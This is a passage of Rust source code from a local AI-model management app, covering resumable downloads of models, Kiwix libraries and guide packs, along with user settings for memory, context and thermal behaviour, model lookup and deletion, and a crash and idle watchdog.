                &app.paths,
                &model,
                &existing,
                cancel,
                |p| {
                    if last.elapsed().as_millis() >= 250 || p.done == p.total {
                        last = Instant::now();
                        let ev = DownloadEvent {
                            id: task_id.clone(),
                            name: name.clone(),
                            needs,
                            done: p.done,
                            total: p.total,
                            finished: false,
                            error: None,
                            paused: false,
                        };
                        app.active_downloads.lock().unwrap_or_else(|e| e.into_inner()).insert(task_id.clone(), ev.clone());
                        app.bus.emit(AppEvent::Download(ev));
                    }
                },
            )
            .await;
            if result.is_err() && app.settle_paused_download(&task_id) {
                dl_guard.finish();
                return;
            }
            dl_guard.finish();
            let (finished, error) = match result {
                Ok(_) => {
                    app.invalidate_installed_cache();
                    app.sync_available_models();
                    (true, None)
                }
                Err(e) => (false, Some(format!("{e:#}"))),
            };
            app.bus.emit(AppEvent::Download(DownloadEvent {
                id: task_id,
                name,
                needs,
                done: 0,
                total: 0,
                finished,
                error,
                paused: false,
            }));
        });
        Ok(id)
    }

    /// Starts downloading the judge's model on the current Tokio runtime, then starts it if enabled.
    pub fn start_download_judge(self: &Arc<Self>) -> anyhow::Result<()> {
        let model = self.catalog.judge.clone().context("this version has no judge model")?;
        let cancel = Arc::new(AtomicBool::new(false));
        {
            let mut downloads = self.downloads.lock().unwrap();
            if downloads.contains_key(JUDGE_DOWNLOAD) {
                bail!("already downloading");
            }
            downloads.insert(JUDGE_DOWNLOAD.into(), cancel.clone());
        }
        self.paused_downloads.remove(JUDGE_DOWNLOAD);
        self.mark_resumable(JUDGE_DOWNLOAD, crate::paused_downloads::ResumeKind::Judge);
        let initial = DownloadEvent {
            id: JUDGE_DOWNLOAD.into(),
            name: JUDGE_NAME.into(),
            needs: None,
            done: 0,
            total: model.quant.size,
            finished: false,
            error: None,
            paused: false,
        };
        self.active_downloads.lock().unwrap().insert(JUDGE_DOWNLOAD.into(), initial.clone());
        self.bus.emit(AppEvent::Download(initial));

        let app = self.clone();
        tokio::spawn(async move {
            let _awake = Awake::hold();
            let dl_guard = DownloadCleanupGuard::new(app.clone(), JUDGE_DOWNLOAD);
            let mut last = Instant::now();
            let dir = installed::judge_dir(&app.paths, &model);
            let result = installed::install_to(&Self::hub(), &dir, &model, cancel, |p| {
                if last.elapsed().as_millis() >= 250 || p.done == p.total {
                    last = Instant::now();
                    let ev = DownloadEvent {
                        id: JUDGE_DOWNLOAD.into(),
                        name: JUDGE_NAME.into(),
                        needs: None,
                        done: p.done,
                        total: p.total,
                        finished: false,
                        error: None,
                        paused: false,
                    };
                    app.active_downloads.lock().unwrap_or_else(|e| e.into_inner()).insert(JUDGE_DOWNLOAD.into(), ev.clone());
                    app.bus.emit(AppEvent::Download(ev));
                }
            })
            .await;
            if result.is_err() && app.settle_paused_download(JUDGE_DOWNLOAD) {
                dl_guard.finish();
                app.bus.emit(AppEvent::Judge);
                return;
            }
            dl_guard.finish();
            let (finished, error) = match result {
                Ok(_) => {
                    app.invalidate_installed_cache();
                    app.sync_available_models();
                    (true, None)
                }
                Err(e) => (false, Some(format!("{e:#}"))),
            };
            app.bus.emit(AppEvent::Download(DownloadEvent {
                id: JUDGE_DOWNLOAD.into(),
                name: JUDGE_NAME.into(),
                needs: None,
                done: 0,
                total: 0,
                finished,
                error,
                paused: false,
            }));
            if finished {
                app.sync_judge().await;
            }
            app.bus.emit(AppEvent::Judge);
        });
        Ok(())
    }

    /// Cancels a running download, or forgets a paused one and deletes its partial files.
    pub fn cancel_download(&self, id: &str) {
        if let Some(cancel) = self.downloads.lock().unwrap().get(id) {
            cancel.store(true, Ordering::Relaxed);
            return;
        }
        if let Some(paused) = self.paused_downloads.remove(id) {
            // Other paused or running downloads may share a folder (knowledge); keep theirs.
            let mut shared = self.paused_downloads.partial_dirs(&self.paths);
            shared.extend(
                self.resumable_downloads
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .values()
                    .flat_map(|k| k.partial_dirs(&self.paths)),
            );
            for dir in paused.resume.partial_dirs(&self.paths) {
                if !shared.contains(&dir) {
                    crate::paused_downloads::remove_partials_in(&dir);
                }
            }
            let mut ev = paused.event();
            ev.paused = false;
            ev.error = Some("download cancelled".into());
            self.bus.emit(AppEvent::Download(ev));
        }
    }

    /// Whether a running download can be paused (and resumed later).
    pub fn can_pause_download(&self, id: &str) -> bool {
        self.resumable_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .contains_key(id)
    }

    /// Stops a running download but keeps its partial files, so [`Self::resume_download`] can
    /// continue it, also after a restart.
    pub fn pause_download(&self, id: &str) {
        if !self.can_pause_download(id) {
            return;
        }
        let cancel = self.downloads.lock().unwrap_or_else(|e| e.into_inner()).get(id).cloned();
        if let Some(cancel) = cancel {
            self.pausing_downloads
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .insert(id.to_string());
            cancel.store(true, Ordering::Relaxed);
        }
    }

    /// Starts a paused download again; it picks up from its partial files.
    pub fn resume_download(self: &Arc<Self>, id: &str) -> anyhow::Result<()> {
        use crate::paused_downloads::ResumeKind;
        let paused = self
            .paused_downloads
            .remove(id)
            .with_context(|| format!("no paused download {id}"))?;
        let started = match paused.resume.clone() {
            ResumeKind::Model { model } => self.start_download_model(*model).map(drop),
            ResumeKind::Judge => self.start_download_judge(),
            ResumeKind::Knowledge { remote } => self.start_download_knowledge(*remote, false).map(drop),
            ResumeKind::CuratedKnowledge {
                slug_name,
                flavour,
                display_title,
                approx_bytes,
            } => self
                .start_download_curated_knowledge(slug_name, flavour, display_title, approx_bytes)
                .map(drop),
            ResumeKind::GuidePack { remote } => self.start_download_guide_pack(*remote).map(drop),
            ResumeKind::CuratedGuidePack { pack_key } => {
                self.start_download_curated_guide_pack(pack_key).map(drop)
            }
        };
        if let Err(e) = started {
            self.paused_downloads.insert(paused);
            return Err(e);
        }
        Ok(())
    }

    /// Remembers how to start a download again, making it pausable.
    fn mark_resumable(&self, id: &str, resume: crate::paused_downloads::ResumeKind) {
        self.resumable_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(id.to_string(), resume);
    }

    /// Call when a download task stops with an error, before its cleanup guard finishes: if the
    /// user paused it, saves it as paused (keeping partial files), tells the UI, and returns
    /// `true` so the task skips its error event.
    fn settle_paused_download(&self, id: &str) -> bool {
        let pausing = self
            .pausing_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id);
        if !pausing {
            return false;
        }
        let Some(resume) = self
            .resumable_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id)
        else {
            return false;
        };
        let last = self
            .active_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(id)
            .cloned();
        let Some(last) = last else {
            return false;
        };
        let paused = crate::paused_downloads::PausedDownload {
            id: id.to_string(),
            name: last.name,
            needs: last.needs,
            done: last.done,
            total: last.total,
            resume,
        };
        let ev = paused.event();
        self.paused_downloads.insert(paused);
        self.bus.emit(AppEvent::Download(ev));
        true
    }

    fn spawn_knowledge_download<F, Fut>(
        self: &Arc<Self>,
        id: String,
        name: String,
        already_downloading_label: &str,
        initial_total: u64,
        resume: crate::paused_downloads::ResumeKind,
        work: F,
    ) -> anyhow::Result<String>
    where
        F: FnOnce(
                Arc<Self>,
                Arc<AtomicBool>,
                Box<dyn FnMut(superviser_core::knowledge::DownloadProgress) + Send>,
            ) -> Fut
            + Send
            + 'static,
        Fut: std::future::Future<Output = anyhow::Result<()>> + Send + 'static,
    {
        let cancel = Arc::new(AtomicBool::new(false));
        {
            let mut downloads = self.downloads.lock().unwrap();
            if downloads.contains_key(&id) {
                bail!("already downloading {already_downloading_label}");
            }
            downloads.insert(id.clone(), cancel.clone());
        }
        self.paused_downloads.remove(&id);
        self.mark_resumable(&id, resume);
        let initial = DownloadEvent {
            id: id.clone(),
            name: name.clone(),
            needs: None,
            done: 0,
            total: initial_total,
            finished: false,
            error: None,
            paused: false,
        };
        self.active_downloads
            .lock()
            .unwrap()
            .insert(id.clone(), initial.clone());
        self.bus.emit(AppEvent::Download(initial));

        let app = self.clone();
        let task_id = id.clone();
        tokio::spawn(async move {
            let _awake = Awake::hold();
            let dl_guard = DownloadCleanupGuard::new(app.clone(), task_id.clone());
            let progress_app = app.clone();
            let progress_id = task_id.clone();
            let progress_name = name.clone();
            let mut last = Instant::now();
            let on_progress: Box<
                dyn FnMut(superviser_core::knowledge::DownloadProgress) + Send,
            > = Box::new(move |p| {
                if last.elapsed().as_millis() >= 250
                    || (p.bytes_total > 0 && p.bytes_done == p.bytes_total)
                {
                    last = Instant::now();
                    let ev = DownloadEvent {
                        id: progress_id.clone(),
                        name: progress_name.clone(),
                        needs: None,
                        done: p.bytes_done,
                        total: p.bytes_total,
                        finished: false,
                        error: None,
                        paused: false,
                    };
                    progress_app
                        .active_downloads
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .insert(progress_id.clone(), ev.clone());
                    progress_app.bus.emit(AppEvent::Download(ev));
                }
            });
            let result = work(app.clone(), cancel, on_progress).await;
            if result.is_err() && app.settle_paused_download(&task_id) {
                dl_guard.finish();
                app.bus.emit(AppEvent::Knowledge);
                return;
            }
            dl_guard.finish();
            let (finished, error) = match result {
                Ok(()) => (true, None),
                Err(e) => (false, Some(format!("{e:#}"))),
            };
            app.bus.emit(AppEvent::Download(DownloadEvent {
                id: task_id,
                name,
                needs: None,
                done: 0,
                total: 0,
                finished,
                error,
                paused: false,
            }));
            app.bus.emit(AppEvent::Knowledge);
        });
        Ok(id)
    }

    /// Starts downloading an offline Kiwix ZIM library on the current Tokio runtime, streaming
    /// progress through [`AppEvent::Download`] and keeping the Mac awake while it runs.
    pub fn start_download_knowledge(
        self: &Arc<Self>,
        remote: superviser_core::knowledge::RemoteLibrary,
        delete_existing_first: bool,
    ) -> anyhow::Result<String> {
        let key = remote.key();
        let id = format!("knowledge:{key}");
        let name = if remote.title.is_empty() {
            key.clone()
        } else {
            remote.title.clone()
        };
        let label = remote.title.clone();
        let total = remote.size_bytes;
        let resume = crate::paused_downloads::ResumeKind::Knowledge {
            remote: Box::new(remote.clone()),
        };
        self.spawn_knowledge_download(id, name, &label, total, resume, move |app, cancel, mut on_progress| async move {
            if delete_existing_first
                && let Err(e) = app.knowledge.delete_library(&key).await
            {
                tracing::warn!("failed deleting previous knowledge library {key} before re-download: {e:#}");
            }
            let client = superviser_core::knowledge::KiwixCatalogClient::new();
            app.knowledge
                .install_remote(&client, &remote, &cancel, &mut on_progress)
                .await
                .map(|_| ())
        })
    }

    /// Resolves a curated Kiwix `(name, flavour)` slug via OPDS and downloads its latest release.
    pub fn start_download_curated_knowledge(
        self: &Arc<Self>,
        slug_name: String,
        flavour: String,
        display_title: String,
        approx_bytes: u64,
    ) -> anyhow::Result<String> {
        let key = superviser_core::knowledge::library_key(&slug_name, &flavour);
        let id = format!("knowledge:{key}");
        let label = display_title.clone();
        let resume = crate::paused_downloads::ResumeKind::CuratedKnowledge {
            slug_name: slug_name.clone(),
            flavour: flavour.clone(),
            display_title: display_title.clone(),
            approx_bytes,
        };
        self.spawn_knowledge_download(
            id,
            display_title,
            &label,
            approx_bytes,
            resume,
            move |app, cancel, mut on_progress| async move {
                let client = superviser_core::knowledge::KiwixCatalogClient::new();
                let Some(remote) = client.lookup_by_name(&slug_name, &flavour).await? else {
                    bail!("No Kiwix release found for {slug_name} ({flavour})");
                };
                app.knowledge
                    .install_remote(&client, &remote, &cancel, &mut on_progress)
                    .await
                    .map(|_| ())
            },
        )
    }

    /// Downloads and installs (or updates) a resolved GitHub Agent Guide Pack.
    pub fn start_download_guide_pack(
        self: &Arc<Self>,
        remote: superviser_core::knowledge::RemoteGuidePack,
    ) -> anyhow::Result<String> {
        let key = remote.key.clone();
        let id = format!("pack:{key}");
        let name = if remote.title.is_empty() {
            key
        } else {
            remote.title.clone()
        };
        let label = remote.title.clone();
        let total = remote.approx_size_bytes;
        let resume = crate::paused_downloads::ResumeKind::GuidePack {
            remote: Box::new(remote.clone()),
        };
        self.spawn_knowledge_download(id, name, &label, total, resume, move |app, cancel, mut on_progress| async move {
            app.knowledge
                .install_remote_pack(&remote, &cancel, &mut on_progress)
                .await
                .map(|_| ())
        })
    }

    /// Resolves a curated Agent Guide Pack by `key` via GitHub and downloads its latest release.
    pub fn start_download_curated_guide_pack(
        self: &Arc<Self>,
        pack_key: String,
    ) -> anyhow::Result<String> {
        let pack = superviser_core::knowledge::curated_guide_pack(&pack_key)
            .with_context(|| format!("unknown curated guide pack: {pack_key}"))?;
        let id = format!("pack:{}", pack.key);
        let display_title = pack.title.to_string();
        let approx_bytes = pack.approx_size_mb * 1024 * 1024;
        let resume = crate::paused_downloads::ResumeKind::CuratedGuidePack {
            pack_key: pack.key.to_string(),
        };
        self.spawn_knowledge_download(
            id,
            display_title,
            pack.title,
            approx_bytes,
            resume,
            move |app, cancel, mut on_progress| async move {
                let http = app.knowledge.github_http_client();
                let remote = superviser_core::knowledge::resolve_github_pack(
                    &http,
                    pack.key,
                    pack.repo,
                    pack.title,
                    pack.tagline,
                    pack.topic_hint,
                    approx_bytes,
                )
                .await?;
                app.knowledge
                    .install_remote_pack(&remote, &cancel, &mut on_progress)
                    .await
                    .map(|_| ())
            },
        )
    }

    /// In-flight and paused downloads.
    pub fn active_downloads(&self) -> Vec<DownloadEvent> {
        let mut out: Vec<DownloadEvent> =
            self.active_downloads.lock().unwrap().values().cloned().collect();
        let paused: Vec<DownloadEvent> = self
            .paused_downloads
            .list()
            .iter()
            .filter(|p| !out.iter().any(|e| e.id == p.id))
            .map(|p| p.event())
            .collect();
        out.extend(paused);
        out
    }

    pub(crate) fn record_external_download(&self, ev: DownloadEvent) {
        self.active_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(ev.id.clone(), ev);
    }

    pub(crate) fn clear_external_download(&self, id: &str) {
        self.downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id);
        self.active_downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id);
    }

    /// Invalidates the cached installed-models and judge lists (called after downloads, deletions, or rescans).
    pub fn invalidate_installed_cache(&self) {
        let mut cache = self.installed_cache.lock().unwrap();
        let mut judge_cache = self.judge_installed_cache.lock().unwrap();
        self.installed_cache_gen.fetch_add(1, Ordering::SeqCst);
        *cache = None;
        *judge_cache = None;
    }

    /// The app's own models, then those found from other apps (an id the app has wins).
    /// Cached in memory so UI `render()` calls never walk `paths.models()` per frame.
    pub fn installed(&self) -> Vec<InstalledModel> {
        let cache_gen = {
            let cache = self.installed_cache.lock().unwrap();
            if let Some(cached) = cache.as_ref() {
                return cached.clone();
            }
            self.installed_cache_gen.load(Ordering::SeqCst)
        };
        let mut models = installed::list(&self.paths);
        for m in &mut models {
            if m.model.format.is_splash()
                && m.model.splash_resident_bytes == 0
                && let Some(curated) = self.catalog.curated_for(&m.model.repo, m.model.format)
                && curated.splash_resident_bytes > 0
            {
                m.model.splash_resident_bytes = curated.splash_resident_bytes;
            }
        }
        for found in &self.discovery.lock().unwrap().models {
            if !models.iter().any(|m| m.id == found.id) {
                let mut found = found.clone();
                // A curated model keeps its curated name, whoever downloaded it.
                if let Some(curated) = self.catalog.models.iter().find(|c| c.repo.eq_ignore_ascii_case(&found.model.repo)) {
                    found.model.name = curated.name.clone();
                }
                models.push(found);
            }
        }
        let mut cache = self.installed_cache.lock().unwrap();
        if self.installed_cache_gen.load(Ordering::SeqCst) == cache_gen {
            *cache = Some(models.clone());
        }
        models
    }

    pub fn find_installed(&self, id: &str) -> Option<InstalledModel> {
        self.installed().into_iter().find(|m| m.id == id)
    }

    /// Deletes one of the app's own models. Other apps' files are never touched.
    pub fn delete_model(&self, id: &str) -> anyhow::Result<()> {
        if self.models().iter().any(|m| m.id == id && !matches!(m.state, LoadState::Failed { .. })) {
            bail!("Unload the model before deleting it.");
        }
        let model = self.find_installed(id).with_context(|| format!("{id} is not installed"))?;
        if model.source != Source::App {
            bail!("{} belongs to {}; remove it there.", model.model.name, model.source.label());
        }
        self.conversations.forget(id);
        let file_key = Self::model_file_key(id);
        let splash_cache = self.paths.splash_prefix_cache().join(&file_key);
        if splash_cache.exists() {
            let _ = std::fs::remove_dir_all(&splash_cache);
        }
        let basalt_cache = self.paths.basalt_cache_dir().join(&file_key);
        if basalt_cache.exists() {
            let _ = std::fs::remove_dir_all(&basalt_cache);
        }
        installed::remove(&self.paths, id)?;
        self.invalidate_installed_cache();
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// User-configured KV cache quantization policy (`Auto` vs `AlwaysQ8`).
    pub fn kv_cache_policy(&self) -> KvCachePolicy {
        self.settings.lock().unwrap().kv_cache_policy
    }

    /// Persists the KV cache quantization policy and refreshes offered/available model fits.
    pub fn set_kv_cache_policy(&self, policy: KvCachePolicy) -> anyhow::Result<()> {
        self.settings.lock().unwrap().kv_cache_policy = policy;
        self.save_settings()?;
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// User-configured KV cache placement policy (`Auto`, `GpuOnly`, `PreferRam`).
    pub fn kv_offload_policy(&self) -> KvOffloadPolicy {
        self.settings.lock().unwrap().kv_offload_policy
    }

    /// Persists the KV cache placement policy and refreshes offered/available model fits.
    pub fn set_kv_offload_policy(&self, policy: KvOffloadPolicy) -> anyhow::Result<()> {
        self.settings.lock().unwrap().kv_offload_policy = policy;
        self.save_settings()?;
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// Current Thermal Mode (`FullSpeed`, `Auto`, `Quiet`, `Cool`).
    pub fn thermal_mode(&self) -> ThermalMode {
        self.settings.lock().unwrap().thermal_mode
    }

    /// Persists Thermal Mode and updates the live guard thermal pacer immediately.
    pub fn set_thermal_mode(&self, mode: ThermalMode) -> anyhow::Result<()> {
        self.settings.lock().unwrap().thermal_mode = mode;
        self.thermal_pacer.set_mode(mode);
        self.save_settings()?;
        self.emit_status();
        Ok(())
    }

    /// Pushes `ThermalMode`'s Splash Energy Mode percentage (`POST /v1/gpu-share`) live to every
    /// running Splash server without restarting models.
    pub async fn sync_splash_gpu_share(&self, mode: ThermalMode) {
        let percent = mode.splash_live_gpu_share_percent();
        let targets: Vec<(String, String, Option<String>)> = {
            let running = self.running.lock().await;
            running
                .values()
                .filter_map(|r| match &r.server {
                    ModelServer::Splash(s) => Some((
                        s.alias.clone(),
                        s.base_url(),
                        s.api_key().map(str::to_string),
                    )),
                    _ => None,
                })
                .collect()
        };
        if targets.is_empty() {
            return;
        }
        let client = self.local_http.clone();
        for (alias, base_url, api_key) in targets {
            let url = format!("{base_url}/v1/gpu-share");
            let mut req = client
                .post(&url)
                .timeout(Duration::from_secs(6))
                .json(&serde_json::json!({ "percent": percent }));
            if let Some(key) = &api_key {
                req = req.bearer_auth(key);
            }
            match req.send().await {
                Ok(resp) if resp.status().is_success() => {
                    tracing::info!("{alias}: updated live Splash GPU share to {percent}%");
                }
                Ok(resp) => {
                    tracing::debug!(
                        "{alias}: Splash POST /v1/gpu-share ({percent}%) returned {}",
                        resp.status()
                    );
                }
                Err(e) => {
                    tracing::debug!("{alias}: Splash POST /v1/gpu-share ({percent}%) failed: {e:#}");
                }
            }
        }
    }

    /// Cached host thermal snapshot (macOS thermal pressure or NVIDIA GPU temperature).
    pub fn thermal_status(&self) -> ThermalStatus {
        self.thermal_pacer.thermal_status()
    }

    /// User-configured host RAM reserve override in whole GiB (`None` = system minimum).
    pub fn reserved_ram_gb(&self) -> Option<u32> {
        self.settings.lock().unwrap().reserved_ram_gb
    }

    /// Effective host RAM reserve in whole GiB (explicit setting or system minimum),
    /// clamped to this machine's `[min_reserve_gb, max_reserve_gb]` range.
    pub fn effective_reserved_ram_gb(&self) -> u32 {
        let min_gb = self.hardware.min_reserve_gb();
        let max_gb = self.hardware.max_reserve_gb();
        let raw = self.reserved_ram_gb().unwrap_or(min_gb);
        if max_gb > 0 {
            raw.clamp(min_gb, max_gb)
        } else {
            raw.max(min_gb)
        }
    }

    /// Persists the "Reserve for other apps" memory reserve and refreshes offered/available fits.
    pub fn set_reserved_ram_gb(&self, reserve_gb: Option<u32>) -> anyhow::Result<()> {
        let max_gb = self.hardware.max_reserve_gb();
        let normalized = reserve_gb
            .map(|gb| if max_gb > 0 { gb.min(max_gb) } else { gb })
            .filter(|&gb| gb > self.hardware.min_reserve_gb());
        self.settings.lock().unwrap().reserved_ram_gb = normalized;
        self.save_settings()?;
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// User-configured target maximum context window (`Auto (Max)` by default).
    pub fn context_target(&self) -> ContextTarget {
        let s = self.settings.lock().unwrap();
        if s.context_target_configured {
            s.context_target
        } else {
            ContextTarget::MaxNative
        }
    }

    /// Persists the target maximum context window and refreshes offered/available model fits.
    pub fn set_context_target(&self, target: ContextTarget) -> anyhow::Result<()> {
        {
            let mut s = self.settings.lock().unwrap();
            s.context_target = target;
            s.context_target_configured = true;
        }
        self.save_settings()?;
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// Combined fit options from the active user settings.
    pub fn fit_options(&self) -> FitOptions {
        let s = self.settings.lock().unwrap();
        FitOptions {
            kv_policy: s.kv_cache_policy,
            kv_offload: s.kv_offload_policy,
            context_target: if s.context_target_configured {
                s.context_target
            } else {
                ContextTarget::MaxNative
            },
        }
    }

    /// Returns any per-model default run overrides configured for `model_id`.
    pub fn model_run_config(&self, model_id: &str) -> ModelRunConfig {
        self.settings
            .lock()
            .unwrap()
            .model_run_configs
            .get(model_id)
            .cloned()
            .unwrap_or_default()
    }

    /// Saves per-model default run overrides for `model_id` (removing the entry when reset to defaults).
    pub fn set_model_run_config(
        &self,
        model_id: &str,
        cfg: ModelRunConfig,
    ) -> anyhow::Result<()> {
        let cleaned = cfg.sanitized();
        {
            let mut s = self.settings.lock().unwrap();
            match cleaned.reasoning {
                Some(level) if level != ReasoningLevel::Default => {
                    s.model_reasoning.insert(model_id.to_string(), level);
                }
                _ => {
                    s.model_reasoning.remove(model_id);
                }
            }
            if cleaned.is_empty() {
                s.model_run_configs.remove(model_id);
            } else {
                s.model_run_configs.insert(model_id.to_string(), cleaned);
            }
        }
        self.save_settings()?;
        self.sync_reasoning();
        self.sync_available_models();
        self.bus.emit(AppEvent::Reasoning);
        self.bus.emit(AppEvent::Discovery);
        Ok(())
    }

    /// Fit options taking any per-model `context_target` override into account.
    pub fn fit_options_for_model(&self, model_id: &str) -> FitOptions {
        let mut opts = self.fit_options();
        if let Some(target) = self.model_run_config(model_id).context_target {
            opts.context_target = target;
        }
        opts
    }

    /// Resolves effective sampling defaults for `model_id` by layering per-model overrides on top
    /// of curated/model-card sampling defaults.
    pub fn effective_sampling_for_model(
        &self,
        model_id: &str,
        base: Option<catalog::Sampling>,
    ) -> Option<catalog::Sampling> {
        self.model_run_config(model_id).apply_to_sampling(base)
    }

    /// Fits `model` using both global settings and any per-model context override for `model_id`.
    pub fn fit_for_model_id(&self, model_id: &str, model: &CatalogModel) -> Option<Fit> {
        model.fit_for_hardware(&self.model_hardware(), self.fit_options_for_model(model_id))
    }

    /// Curated catalog offers sized for this machine under the active fit options.
    pub fn catalog_offers(&self) -> Vec<catalog::Offer> {
        self.catalog
            .offers_with_options(&self.model_hardware(), self.fit_options())
    }

    pub fn fit(&self, model: &CatalogModel) -> Option<Fit> {
        model.fit_for_hardware(&self.model_hardware(), self.fit_options())
    }

    /// Estimates how `model` would fit (and its auto-maximized context window) at a specific
    /// `reserve_gb` preset (`None` = system minimum / Max AI).
    pub fn fit_for_reserve(&self, model: &CatalogModel, reserve_gb: Option<u32>) -> Option<Fit> {
        model.fit_for_hardware(&self.model_hardware_for_reserve(reserve_gb), self.fit_options())
    }

    /// Detailed context window estimate (memory KV capacity vs. model native capability vs. user
    /// context cap) under the active Reserve setting.
    pub fn estimate_context(&self, model: &CatalogModel) -> catalog::ContextEstimate {
        model.estimate_context(&self.model_hardware(), self.fit_options())
    }

    /// Detailed context window estimate at a hypothetical `reserve_gb` preset (`None` = Max AI).
    pub fn estimate_context_for_reserve(
        &self,
        model: &CatalogModel,
        reserve_gb: Option<u32>,
    ) -> catalog::ContextEstimate {
        model.estimate_context(&self.model_hardware_for_reserve(reserve_gb), self.fit_options())
    }

    /// Every loaded, loading or failed model, most recently used first.
    pub fn models(&self) -> Vec<LoadedModel> {
        self.models.lock().unwrap().clone()
    }

    /// One line for the menu and simple checks: a running model if any (the most recently
    /// used), else one loading, else one that failed.
    pub fn status(&self) -> ServerStatus {
        let models = self.models.lock().unwrap();
        let pick = |want: fn(&LoadState) -> bool| models.iter().find(|m| want(&m.state));
        if let Some(m) = pick(|s| matches!(s, LoadState::Running { .. })) {
            let LoadState::Running { context } = m.state else { unreachable!() };
            return ServerStatus::Running { model: m.id.clone(), name: m.name.clone(), context };
        }
        if let Some(m) = pick(|s| matches!(s, LoadState::Loading { .. })) {
            let LoadState::Loading { progress, stage } = &m.state else { unreachable!() };
            return ServerStatus::Loading {
                model: m.id.clone(),
                name: m.name.clone(),
                progress: *progress,
                stage: stage.clone(),
            };
        }
        if let Some(m) = pick(|s| matches!(s, LoadState::Failed { .. })) {
            let LoadState::Failed { error } = &m.state else { unreachable!() };
            return ServerStatus::Failed { model: m.id.clone(), error: error.clone() };
        }
        ServerStatus::Stopped
    }

    /// A loaded model and its context.
    pub fn loaded(&self, id: &str) -> Option<(InstalledModel, u64)> {
        if crate::peers::is_remote_model_id(id) {
            return self.peers.remote_model(id).map(|m| (m.installed, m.context));
        }
        let context = self.models.lock().unwrap().iter().find_map(|m| match m.state {
            LoadState::Running { context } if m.id == id => Some(context),
            _ => None,
        })?;
        self.find_installed(id).map(|m| (m, context))
    }

    /// The most recently used loaded model.
    pub fn latest_model(&self) -> Option<(InstalledModel, u64)> {
        let id = self
            .models
            .lock()
            .unwrap()
            .iter()
            .find(|m| matches!(m.state, LoadState::Running { .. }))?
            .id
            .clone();
        self.loaded(&id)
    }

    /// Every loaded model, most recently used first.
    pub fn loaded_models(&self) -> Vec<(InstalledModel, u64)> {
        let ids: Vec<String> = self
            .models
            .lock()
            .unwrap()
            .iter()
            .filter(|m| matches!(m.state, LoadState::Running { .. }))
            .map(|m| m.id.clone())
            .collect();
        ids.iter().filter_map(|id| self.loaded(id)).collect()
    }

    /// Marks a model as just used, so it's the last one suggested for unloading.
    pub fn touch(&self, id: &str) {
        let mut models = self.models.lock().unwrap();
        if let Some(index) = models.iter().position(|m| m.id == id) {
            let model = models.remove(index);
            models.insert(0, model);
        }
        drop(models);
        self.last_activity.lock().unwrap().insert(id.to_string(), Instant::now());
    }

    /// Resolves `requested_model` (alias, id, or default running model), increments its in-flight
    /// call count, and updates its last-activity timestamp.
    fn record_call_start(&self, requested_model: Option<&str>) -> Option<String> {
        let model_id = {
            let models = self.models.lock().unwrap();
            let running = |m: &&LoadedModel| matches!(m.state, LoadState::Running { .. });
            requested_model
                .and_then(|req| {
                    models
                        .iter()
                        .filter(running)
                        .find(|m| m.alias == req || m.id == req)
                        .or_else(|| {
                            models
                                .iter()
                                .filter(running)
                                .find(|m| m.alias.eq_ignore_ascii_case(req))
                        })
                        .map(|m| m.id.clone())
                })
                .or_else(|| models.iter().find(running).map(|m| m.id.clone()))
        };
        if let Some(id) = &model_id {
            self.last_activity.lock().unwrap().insert(id.clone(), Instant::now());
            *self.active_calls.lock().unwrap().entry(id.clone()).or_insert(0) += 1;
        }
        model_id
    }

    /// Whether any built-in or OpenCode ACP chat currently has an active turn.
    pub fn any_chat_busy(&self) -> bool {
        self.chats.any_busy() || !self.engines.all_busy().is_empty()
    }

    /// Configured idle auto-unload timeout in minutes (`None` = never auto-unload).
    /// On memory-constrained machines (≤ 24 GiB RAM) this defaults to 15 minutes until the user
    /// explicitly selects another timeout or turns it off.
    pub fn idle_unload_minutes(&self) -> Option<u32> {
        let s = self.settings.lock().unwrap();
        effective_idle_unload_minutes(&s, self.hardware.total_memory)
    }

    /// Updates the idle auto-unload timeout (`None` or `Some(0)` disables it).
    pub fn set_idle_unload_minutes(&self, minutes: Option<u32>) -> anyhow::Result<()> {
        let normalized = minutes.filter(|&m| m > 0);
        {
            let mut s = self.settings.lock().unwrap();
            s.idle_unload_configured = true;
            s.idle_unload_minutes = normalized;
        }
        self.save_settings()
    }

    /// Updates whether an OS notification is shown when an idle model is automatically unloaded.
    pub fn set_notify_idle_unload(&self, enabled: bool) -> anyhow::Result<()> {
        {
            self.settings.lock().unwrap().notify_idle_unload = enabled;
        }
        self.save_settings()
    }

    /// Runs one supervision pass: detects crashed model/judge child processes and unloads models
    /// that have been idle past `idle_unload_minutes`.
    pub async fn check_health_and_idle(&self) {
        // 1. Crash watchdog for running model servers.
        let mut crashed: Vec<(String, String, ModelFormat)> = Vec::new();
        {
            let mut running = self.running.lock().await;
            let dead_ids: Vec<String> = running
                .iter_mut()
                .filter_map(|(id, r)| (!r.server.is_running()).then_some(id.clone()))
                .collect();
            for id in dead_ids {
                if let Some(dead) = running.remove(&id) {
                    self.remember_pid(&Self::model_file_key(&id), None);
                    self.last_activity.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
                    self.active_calls.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
                    crashed.push((id, dead.model.name, dead.model.format));
                }
            }
            // Update `self.models` before dropping `running` (canonical `running -> models` order)
            // so concurrent `load_model`/`ensure_model_loaded` never observes `Running` for a dead server.
            if !crashed.is_empty() {
                let mut models = self.models.lock().unwrap_or_else(|e| e.into_inner());
                for (id, name, format) in &crashed {
                    tracing::warn!("watchdog: model server for {name} ({id}) exited unexpectedly");
                    let prefix = match format {
                        ModelFormat::Gguf => "llama-server",
